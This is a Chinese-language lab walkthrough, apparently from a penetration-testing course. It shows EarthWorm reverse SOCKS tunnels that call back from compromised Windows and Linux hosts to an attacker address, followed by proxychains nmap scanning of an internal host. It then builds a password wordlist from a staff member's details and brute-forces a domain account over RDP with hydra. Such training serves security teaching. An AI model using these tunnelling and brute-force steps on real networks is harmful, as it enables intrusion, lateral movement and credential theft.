---
title: "EarthWorm 隧道代理"
date: 2026-05-05T09:00:00+08:00
categories: ["渗透测试"]
tags: ["渗透测试", "隧道与转发"]
description: "通过在Windows服务器和Linux服务器使用EarthWorm隧道代理，进行横向扫描内网。"
---

## 【实验目的】

通过在Windows服务器和Linux服务器使用EarthWorm隧道代理，进行横向扫描内网。

## 【知识点】

EarthWorm隧道代理

## 【实验原理】

EarthWorm（ew）是一套便携式的网络穿透工具，具有 SOCKS v5服务架设和端口转发两大核心功能，能够以“正向”、“反向”、“多级级联”等方式打通一条网络隧道，直达网络深处，可在复杂网络环境下完成网络穿透。工具包中提供了多种可执行文件，以适用Linux、Windows、MacOS、Arm-Linux 等不同的操作系统。

## 【软件工具】

- 服务器：Windows Server 2008 1台；防火墙 1台；Kali Linux台；Centos 7 1台；Windows 10 1台；Windows 2016 1台；
- 交换机/路由：交换机 4台；路由器 1台；
- 软件：EarthWorm；

## 【实验拓扑】

![EarthWorm 隧道代理：【实验拓扑】 配图 1](/images/security/sec-2b4effa65511.webp)

## 【实验预期】

1.在Windows做反向隧道代理进行横向渗透。
2.在Linux做反向隧道代理进行横向渗透。
3.搜索关于内网主机的相关信息并爆破口令。

## 【实验步骤】

### 1.信息收集

#### （1）登录攻击机1-kali Linux

单击上方菜单栏中的【环境申请】按钮启动实验拓扑，选择拓扑图中左上方的【攻击机1-kali Linux】，按右键，在弹出的菜单中选择【控制台】，输入用户名密码root/com.1234，登录【攻击机1-kali Linux】界面，如下图所示。

![EarthWorm 隧道代理：（1）登录攻击机1-kali Linux 配图 2](/images/security/sec-2b4effa65511.webp)

右键桌面，弹出的菜单栏中选择【Open Terminal Here】，打开操作机终端，如下图所示。

![EarthWorm 隧道代理：（1）登录攻击机1-kali Linux 配图 3](/images/security/sec-83e370e07888.webp)

输入以下命令并按回车，使用rdesktop命令远程目标服务器，并开启Kali Linux本机的共享目录，共享目录在根目录下的tools文件夹，最后使用800x600的分辨率，如下图所示。

```
rdesktop -u test -p Admin@123. 202.1.10.34 -r disk:h=/tools -g 800x600
```

![EarthWorm 隧道代理：（1）登录攻击机1-kali Linux 配图 4](/images/security/sec-af8ac4264161.webp)

> 注：由第六单元的子任务6.1.1添加用户，用户名为【test】，密码为【Admin@123.】。

当显示【Do you trust this certificate （yes/no）?】，输入yes并按回车，弹出目标服务器的远程桌面窗口，等待用户相关配置，至到进入桌面，如下图所示。

![EarthWorm 隧道代理：（1）登录攻击机1-kali Linux 配图 5](/images/security/sec-66f204210755.webp)

关闭该窗口，再次输入以下命令并按回车，如下图所示。

```
rdesktop -u test -p Admin@123. 202.1.10.34 -r disk:h=/tools -g 800x600
```

![EarthWorm 隧道代理：（1）登录攻击机1-kali Linux 配图 6](/images/security/sec-3a8fd9a33e8e.webp)

> 注：此步骤重新刷新kali linux 共享到目标主机的连接。

#### （2）发现10.0.18.22地址

单击任务栏上的【Windows 资源管理器】，依次双击【计算机】→【本地磁盘 C】，发现10.0.18.22快捷链接，双击【10.0.18.22】图标的文件，由此可发现10.0.18.22是个可疑的地址，如下图所示。

![EarthWorm 隧道代理：（2）发现10.0.18.22地址 配图 7](/images/security/sec-f1ec82a7813f.webp)
![EarthWorm 隧道代理：（2）发现10.0.18.22地址 配图 8](/images/security/sec-958db839bb2c.webp)

在桌面shift+右键，弹出菜单后选择【在此处打开命令提示符】，如下图所示。

![EarthWorm 隧道代理：（2）发现10.0.18.22地址 配图 9](/images/security/sec-3f61259f4d81.webp)

使用ping命令尝试去ping这个内网地址，结果发现是可以ping通，该设备是存活的状态，如下图所示。

![EarthWorm 隧道代理：（2）发现10.0.18.22地址 配图 10](/images/security/sec-2ebc3274a9e0.webp)

> 注：由于10.0.18.22是内网地址，外部攻击机无法直接去连接该内网地址，需通过隧道代理，代理到攻击机，才可进行下一步的渗透。

### 2.Windows隧道代理

#### （1）本地1080与8080做端口转发

回到【攻击机1-kali Linux】界面，再次新建终端输入以下命令并按回车，使用EarthWorm工具开启socks5代理由本地端口1080与8080做端口转发，如下图所示。

```
/tools/ew -s rcsocks -l 1080 -e 8080 &
```

![EarthWorm 隧道代理：（1）本地1080与8080做端口转发 配图 11](/images/security/sec-606a21392bb8.webp)

使用vim命令创建并编辑/etc/proxychians4.conf文件，如下图所示。

![EarthWorm 隧道代理：（1）本地1080与8080做端口转发 配图 12](/images/security/sec-b1e00dddedb3.webp)

按【i】键启用编辑模式，查看proxychians4.conf文件末尾处是否为socks5代理本地127.0.0.1的1080端口，如下图所示。

![EarthWorm 隧道代理：（1）本地1080与8080做端口转发 配图 13](/images/security/sec-22c0203318f4.webp)

编辑完成后，按下【Esc】键，退出编辑模式，输入 【:wq!】 命令并按下回车键，保存并退出文件编辑模式，如下图所示。

![EarthWorm 隧道代理：（1）本地1080与8080做端口转发 配图 14](/images/security/sec-7f8e5a063cb7.webp)

#### （2）上传EarthWorm的Windows版

回到远程桌面窗口，依次双击【计算机】→【kali上的h系统文件夹】，进入Kali Linux本机的共享目录，并复制【ew.exe】到桌面，如下图所示。

![EarthWorm 隧道代理：（2）上传EarthWorm的Windows版 配图 15](/images/security/sec-3aaee73b6c57.webp)

#### （3）执行反向代理

再次新建命令提示符窗口，输入以下命令并按回车，使用EarthWorm工具做socks代理连接攻击机1-kali Linux的端口8080，如下图所示。

```
ew  -s rssocks -d 67.220.91.30 -e 8080
```

![EarthWorm 隧道代理：（3）执行反向代理 配图 16](/images/security/sec-9b424c1c7f9d.webp)

#### （4）通过隧道代理使用NMAP扫描内网地址

回到【攻击机1-kali Linux】界面，新建终端输入以下命令并按回车，使用proxychians代理nmap工具绕过防火墙ICMP限制，并扫描指定范围的端口，如下图所示。

```
proxychains nmap -Pn -sT -p 21,22,23,25,80，135,139,445,3306,3389 10.0.18.22
```

![EarthWorm 隧道代理：（4）通过隧道代理使用NMAP扫描内网地址 配图 17](/images/security/sec-f516062c4907.webp)

> 注：需等待几分钟，因隧道代理减缓了nmap的扫描速度。
> -Pn=指定绕过防防火墙，解除禁Ping
> -sT=指定对TCP进行端口扫描
> -p=指定端口范围

得出结果10.0.18.22存在端口有139、139、445三个端口，如下图所示。

![EarthWorm 隧道代理：（4）通过隧道代理使用NMAP扫描内网地址 配图 18](/images/security/sec-44fe8efffaee.webp)

### 3.Linux隧道代理

#### （1）本地1088与8088做端口转发

输入以下命令并按回车，使用EarthWorm工具开启socks5代理由本地端口1088与8088做端口转发，如下图所示。

```
/tools/ew -s rcsocks -l 1088 -e 8088 &
```

![EarthWorm 隧道代理：（1）本地1088与8088做端口转发 配图 19](/images/security/sec-3513cadd52a1.webp)

使用vim命令创建并编辑/etc/proxychians4.conf文件，如下图所示。

![EarthWorm 隧道代理：（1）本地1088与8088做端口转发 配图 20](/images/security/sec-b1e00dddedb3.webp)

按【i】键启用编辑模式，在proxychians4.conf文件末尾处修改以下内容，使用socks5代理本地127.0.0.1的1088端口，如下图所示。

```
socks5 127.0.0.1 1088
```

![EarthWorm 隧道代理：（1）本地1088与8088做端口转发 配图 21](/images/security/sec-06a74f60c645.webp)

编辑完成后，按下【Esc】键，退出编辑模式，输入 【:wq!】 命令并按下回车键，保存并退出文件编辑模式，如下图所示。

![EarthWorm 隧道代理：（1）本地1088与8088做端口转发 配图 22](/images/security/sec-7f8e5a063cb7.webp)

#### （2）上传EarthWorm的Linux版

新建Linux终端，输入以下命令并按回车，使用scp命令由根目录下的`tools`文件夹的ew文件至使用202.1.10.57的/bin目录，同时使用如下图所示。

```
scp /tools/ew test@202.1.10.57:/bin
```

![EarthWorm 隧道代理：（2）上传EarthWorm的Linux版 配图 23](/images/security/sec-639db23b3160.webp)

> 注：由第六单元的6.2子任务，利用SUID方式提权添加test用户为root权限，密码为Com.1234。

输入以下命令并按下回车，远程连接目标服务器的SSH，202.1.10.57服务器ssh用户名为【test】，密码为【Com.1234】。如下图所示。

```
ssh test@202.1.10.57
```

![EarthWorm 隧道代理：（2）上传EarthWorm的Linux版 配图 24](/images/security/sec-3e267d0fc3ec.webp)

#### （3）执行反向代理

输入以下命令并按下回车，使用chmod命令给予/bin目录下的ew文件执行权限，同时使用EarthWorm工具做socks代理连接攻击机1-kali Linux的端口8088，如下图所示。

```
ew  -s rssocks -d 67.220.91.30 -e 8088
```

![EarthWorm 隧道代理：（3）执行反向代理 配图 25](/images/security/sec-5b60450d60b6.webp)

#### （4）通过隧道代理使用NMAP扫描内网地址

新建终端输入以下命令并按回车，使用proxychians代理nmap工具绕过防火墙ICMP限制，并扫描指定范围的端口，如下图所示。

```
proxychains nmap -Pn -sT -p 21,22,23,25,80，135,139,445,3306,3389 10.0.18.22
```

![EarthWorm 隧道代理：（4）通过隧道代理使用NMAP扫描内网地址 配图 26](/images/security/sec-9423563f849e.webp)

> 注：需等待几分钟，因隧道代理减缓了nmap的扫描速度。
> -Pn=指定绕过防防火墙，解除禁Ping
> -sT=指定对TCP进行端口扫描
> -p=指定端口范围

得出结果10.0.18.22存在端口有139、139、445、3389四个端口，比windows多个3389端口，推测windows server限制由DMZ区访问内网的3389端口，而Linux server则未做该限制，如下图所示。

![EarthWorm 隧道代理：（4）通过隧道代理使用NMAP扫描内网地址 配图 27](/images/security/sec-bc79e0a84278.webp)

输入以下命令并按回车，使用proxychians代理rdesktop远程10.0.18.22，验证是否可正常访问RDP服务，如下图所示。

```
proxychains rdesktop 10.0.18.22
```

![EarthWorm 隧道代理：（4）通过隧道代理使用NMAP扫描内网地址 配图 28](/images/security/sec-653e3e5d1239.webp)

当显示【Do you trust this certificate （yes/no）?】，显示证书信息发现该内网主机为域用户，域名为【zhida.com】，计算机名为【jishu】，使用ctrl+z结束远程，如下图所示。

![EarthWorm 隧道代理：（4）通过隧道代理使用NMAP扫描内网地址 配图 29](/images/security/sec-b34c936cf208.webp)

> 注：因不知域用户的账户和密码，需要继续进行信息搜索。

回到远程桌面窗口，在桌面新建命令提示符，进入命令提示符窗口后，输入以下命令并按回车，使用cd命令，进入administrator的桌面，如下图所示。

```
cd C:\Users\Administrator\Desktop
```

![EarthWorm 隧道代理：（4）通过隧道代理使用NMAP扫描内网地址 配图 30](/images/security/sec-a25c14f1d4d9.webp)

分别输入dir和【dir /a】命令并按回车，分别查看administrator桌面的文件，当使用【dir /a】命令时发现一个隐藏文件【xiaowang.conntact.lnk】，如下图所示。

![EarthWorm 隧道代理：（4）通过隧道代理使用NMAP扫描内网地址 配图 31](/images/security/sec-1db9426b3489.webp)

> 注：dir /a为显示隐藏文件。

输入以下命令并按回车，使用xcopy命令，复制当前目录下的【xiaowang.contact.lnk】文件到test桌面下，如下图所示。

```
xcopy /h xiaowang.contact.lnk C:\Users\test\Desktop\ 
```

![EarthWorm 隧道代理：（4）通过隧道代理使用NMAP扫描内网地址 配图 32](/images/security/sec-88ceef1556a2.webp)

> 注：xcopy /h 复制具有隐藏文件和系统文件属性的文件。

在test用户下的桌面，再次新建命令提示符，输入以下命令并按回车，使用attrib命令去除【xiaowang.contact.lnk】文件隐藏属性，如下图所示。

```
attrib -h xiaowang.contact.lnk
```

![EarthWorm 隧道代理：（4）通过隧道代理使用NMAP扫描内网地址 配图 33](/images/security/sec-db879f8a2d75.webp)

> 注：使用attrib命令的-h参数指定文件去除文件隐藏属性。

双击打开【xiaowang.contact.lnk】文件，发现内容为运维测试人员的相关信息，如运维测试人员所属公司、姓名【xiaowang】、所属职务、电子邮箱为【xiaowang@zhida.com】和电话【8046732】，如下图所示。

![EarthWorm 隧道代理：（4）通过隧道代理使用NMAP扫描内网地址 配图 34](/images/security/sec-c42b64bd8156.webp)

单击【姓名和电子邮件】选项卡，除上述相关信息外，发现其中昵称可能为员工号【A0107】，如下图所示。

![EarthWorm 隧道代理：（4）通过隧道代理使用NMAP扫描内网地址 配图 35](/images/security/sec-887f278ff709.webp)

单击【工作】选项卡，该内容为运维测试人员的所属办公室【302】、所属部门【技术部】，其中所属部门【技术部】与发现远程连接10.0.18.22显示证书信息的计算机名为【jishu】相同，如下图所示。

![EarthWorm 隧道代理：（4）通过隧道代理使用NMAP扫描内网地址 配图 36](/images/security/sec-6938d845d184.webp)

> 注：猜测10.0.18.22内网机器可能为xiaowang用户。

准备字典内容，回到Linux终端输入以下命令并按下回车键，使用vim命令创建并编辑TestConn.php文件，如下图所示。

```
vim password.txt
```

![EarthWorm 隧道代理：（4）通过隧道代理使用NMAP扫描内网地址 配图 37](/images/security/sec-95cc09bfe237.webp)

对password.txt文件进行编辑添加相应的密码字典，按【i】键启用编辑模式，并输入以下密码组合，尝试对上述运维测试人员信息进行密码字典组合，如下图所示。

```
xiaowang
xiaowang@zhida.com
8046732
A0107
302
jishu
xiaowangjishubu
xiaowangA0107
xwA0107
XiaoWangZhida
xwzhida
Xiaowangzhida
Xwzhida
xiaowang@A0107.
Xw@A0107.
```

![EarthWorm 隧道代理：（4）通过隧道代理使用NMAP扫描内网地址 配图 38](/images/security/sec-aa4d2949713f.webp)

> 注：尝试进行密码组合，如：员工号+电话、姓名大小全拼+邮箱、姓名+集团名等等。

编辑完成后，按下【Esc】键，退出编辑模式，输入 【:wq!】 命令并按下回车键，保存并退出文件编辑模式，如下图所示。

![EarthWorm 隧道代理：（4）通过隧道代理使用NMAP扫描内网地址 配图 39](/images/security/sec-7f8e5a063cb7.webp)

输入以下命令并按回车，使用hydra工具进行暴力破解10.0.18.22的rdp，尝试使用域账户【xiaowang@zhida.com】去暴力破解域用户的密码，如下图所示。

```
proxychains hydra -l xiaowang@zhida.com -P password.txt   10.0.18.22 rdp
```

![EarthWorm 隧道代理：（4）通过隧道代理使用NMAP扫描内网地址 配图 40](/images/security/sec-96a22dfbe504.webp)

爆破后的结果为域账户【xiaowang@zhida.com】，域密码为【Xw@A0107.】，如下图所示。

![EarthWorm 隧道代理：（4）通过隧道代理使用NMAP扫描内网地址 配图 41](/images/security/sec-1080b120ad32.webp)

输入以下命令并按回车，为了验证所爆破出的管理员口令是否正确，使用proxychians代理rdesktop远程10.0.18.22，如下图所示。

```
proxychains rdesktop -u xiaowang@zhida.com -p Xw@A0107. 10.0.18.22 -g 800x600
```

![EarthWorm 隧道代理：（4）通过隧道代理使用NMAP扫描内网地址 配图 42](/images/security/sec-3600507865c8.webp)

当显示【Do you trust this certificate （yes/no）?】，输入yes并按回车，弹出目标服务器的远程桌面窗口，等待用户相关配置，至到进入桌面，同时发现该主机为域用户，域名为zhida.com，如下图所示。

![EarthWorm 隧道代理：（4）通过隧道代理使用NMAP扫描内网地址 配图 43](/images/security/sec-d0b866c2752c.webp)

发现可成功远程目标机器，如下图所示。

![EarthWorm 隧道代理：（4）通过隧道代理使用NMAP扫描内网地址 配图 44](/images/security/sec-e59cedfcd633.webp)

## 【实验结论】

通过上述操作，分别通过在Windows服务器和Linux服务器使用隧道代理，进行横向扫描内网，爆破口令目标机器得出域账户和密码，了解并掌握如何使用EarthWorm隧道代理工具。
